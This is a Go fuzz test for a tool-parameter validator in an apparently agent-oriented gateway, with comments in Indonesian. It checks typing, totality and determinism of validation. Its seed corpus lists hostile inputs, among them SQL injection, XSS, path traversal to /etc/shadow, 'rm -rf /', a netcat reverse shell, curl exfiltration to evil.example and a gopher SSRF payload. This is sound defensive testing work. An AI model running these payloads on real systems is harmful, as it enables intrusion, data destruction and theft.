package gateway

// Fuzz skema menyeluruh (PLAN/07 §10 item 1): payload acak + injeksi
// dimasukkan ke SETIAP tipe param validator — bukan hanya hostlist.
// Kontrak yang ditegaskan di tiap eksekusi:
//
//  1. Tidak panic/hang pada input apa pun (dipaksa fuzz engine).
//  2. Hasil total: kembalian selalu (clean, nil) ATAU (nil, err).
//  3. Bila sukses, tiap param bertipe benar (int→int64, bool→bool,
//     string-ish→string) dan tidak ada key di luar manifest.
//  4. Deterministik: input sama dua kali → hasil identik (menjaga
//     audit §8.6 ROADMAP: tanpa urutan map yang bocor).

import (
	"encoding/json"
	"reflect"
	"strings"
	"testing"

	"agent1337/internal/registry"
)

func fuzzTool() *registry.Tool {
	min1, max100 := int64(1), int64(100)
	return &registry.Tool{
		Name: "fuzz_target",
		Params: []registry.Param{
			{Name: "ps", Type: registry.ParamString},
			{Name: "pe", Type: registry.ParamEnum, Enum: []string{"alpha", "beta"}},
			{Name: "pi", Type: registry.ParamInt, Min: &min1, Max: &max100},
			{Name: "pb", Type: registry.ParamBool},
			{Name: "ph", Type: registry.ParamHostlist},
			{Name: "pu", Type: registry.ParamURL},
			{Name: "pf", Type: registry.ParamFile},
			{Name: "preq", Type: registry.ParamString, Required: true},
		},
	}
}

// seedsInjeksi: pola serangan yang wajib selalu ada di corpus walau
// mutator tidak menghasilkannya sendiri.
var seedsInjeksi = []string{
	"'; DROP TABLE audit;--",
	"' OR '1'='1",
	"<script>alert(1)</script>",
	"../../etc/passwd",
	"..\\..\\windows\\system32",
	"$(rm -rf /)",
	"`id` ; nc 10.0.0.1 4444 -e /bin/sh",
	"| curl http://evil.example/$(whoami)",
	"att:1/../../secrets.key",
	"task:1; rm -rf /",
	"127.0.0.1/0",
	"0.0.0.0/0, ::/0",
	"http://127.0.0.1:8080/admin?next=javascript:alert(1)",
	"file:///etc/shadow",
	"gopher://127.0.0.1:6379/_FLUSHALL",
	"\x00\x01\x02binary\r\n junk",
	"emoji\u202e\u200b\u0000 mixed \x7f",
	"99999999999999999999999999",
	"1e400",
	"  alpha  ",
	"ALPHA",
	strings.Repeat("A", 4096),
}

func FuzzValidateParams(f *testing.F) {
	for _, s := range seedsInjeksi {
		f.Add(s, int64(5), 1.5, true, "beta")
	}
	f.Add("", int64(0), -1.5, false, "")

	f.Fuzz(func(t *testing.T, s string, i int64, fl float64, b bool, enumRaw string) {
		tool := fuzzTool()

		// Satu nilai hostil divariasikan ke semua bentuk yang bisa dibawa
		// argumen JSON maupun pemanggil Go.
		variants := []any{s, i, fl, b, json.Number(s), nil,
			map[string]any{"nested": s}, []any{s},
		}

		run := func(args map[string]any) (map[string]any, error) {
			clean, err := ValidateParams(tool, args)
			return clean, err
		}

		assertContract := func(args map[string]any) {
			clean, err := run(args)
			// (2) totalitas: sukses berarti clean valid; gagal berarti nil.
			if err == nil && clean == nil {
				t.Fatalf("sukses tapi clean nil untuk args %v", args)
			}
			if err != nil && clean != nil {
				t.Fatalf("gagal tapi clean tidak nil: %v", err)
			}
			if err != nil {
				return
			}
			// (3) bentuk hasil.
			known := map[string]bool{}
			for _, p := range tool.Params {
				known[p.Name] = true
			}
			for k := range clean {
				if !known[k] {
					t.Fatalf("key tak dikenal %q lolos validasi", k)
				}
			}
			for _, p := range tool.Params {
				v, ok := clean[p.Name]
				if !ok {
					continue
				}
				switch p.Type {
				case registry.ParamInt:
					if _, ok := v.(int64); !ok {
						t.Fatalf("param %q bertipe %T, want int64", p.Name, v)
					}
					n := v.(int64)
					if p.Min != nil && n < *p.Min || p.Max != nil && n > *p.Max {
						t.Fatalf("param %q = %d di luar batas manifest", p.Name, n)
					}
				case registry.ParamBool:
					if _, ok := v.(bool); !ok {
						t.Fatalf("param %q bertipe %T, want bool", p.Name, v)
					}
				case registry.ParamString, registry.ParamEnum,
					registry.ParamHostlist, registry.ParamURL, registry.ParamFile:
					if _, ok := v.(string); !ok {
						t.Fatalf("param %q bertipe %T, want string", p.Name, v)
					}
				}
			}
		}

		// (a) satu param diserang satu-satu — injeksi di setiap param.
		for _, p := range tool.Params {
			for _, v := range variants {
				assertContract(map[string]any{"preq": "ok", p.Name: v})
			}
		}
		// (b) semua param diserang bersamaan.
		all := map[string]any{}
		for _, p := range tool.Params {
			all[p.Name] = s
		}
		assertContract(all)
		// (c) enum dari fuzzer (cakup lewat input enumRaw).
		assertContract(map[string]any{"preq": "ok", "pe": enumRaw})
		// (d) int dari fuzzer + string numerik.
		assertContract(map[string]any{"preq": "ok", "pi": i})
		assertContract(map[string]any{"preq": "ok", "pi": s})
		// (e) tanpa param wajib → harus error, bukan sukses diam.
		if _, err := run(map[string]any{"ps": s}); err == nil {
			t.Fatal("param wajib hilang tidak ditolak")
		}
		// (f) determinisme: input sama → hasil identik.
		for _, args := range []map[string]any{
			{"preq": "ok", "pi": i},
			{"preq": s, "ph": s, "pu": s},
		} {
			c1, e1 := run(args)
			c2, e2 := run(args)
			if (e1 == nil) != (e2 == nil) || (e1 != nil && e1.Error() != e2.Error()) {
				t.Fatalf("error tidak deterministik untuk %v: %v vs %v", args, e1, e2)
			}
			if e1 == nil && !reflect.DeepEqual(c1, c2) {
				t.Fatalf("clean tidak deterministik untuk %v: %v vs %v", args, c1, c2)
			}
		}
	})
}
